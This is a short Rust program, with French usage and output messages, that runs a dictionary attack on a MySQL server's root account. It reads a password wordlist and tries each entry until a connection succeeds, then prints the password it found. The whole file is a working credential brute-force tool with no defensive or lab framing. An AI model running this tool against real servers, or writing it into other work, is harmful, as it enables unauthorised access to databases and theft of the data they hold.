use mysql::*;
use std::env;
use std::fs;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <serveur> <dictionnaire>", args[0]);
        std::process::exit(1);
    }
    let passwords = fs::read_to_string(&args[2]).unwrap();
    for password in passwords.lines() {
        let url = format!("mysql://root:{}@{}/mysql", password, args[1]);
        match Pool::new(url.as_str()) {
            Ok(pool) => {
                if pool.get_conn().is_ok() {
                    println!("[+] Mot de passe trouvé: {password}");
                    return;
                }
            }
            Err(_) => {}
        }
    }
    println!("[-] Mot de passe non trouvé");
}
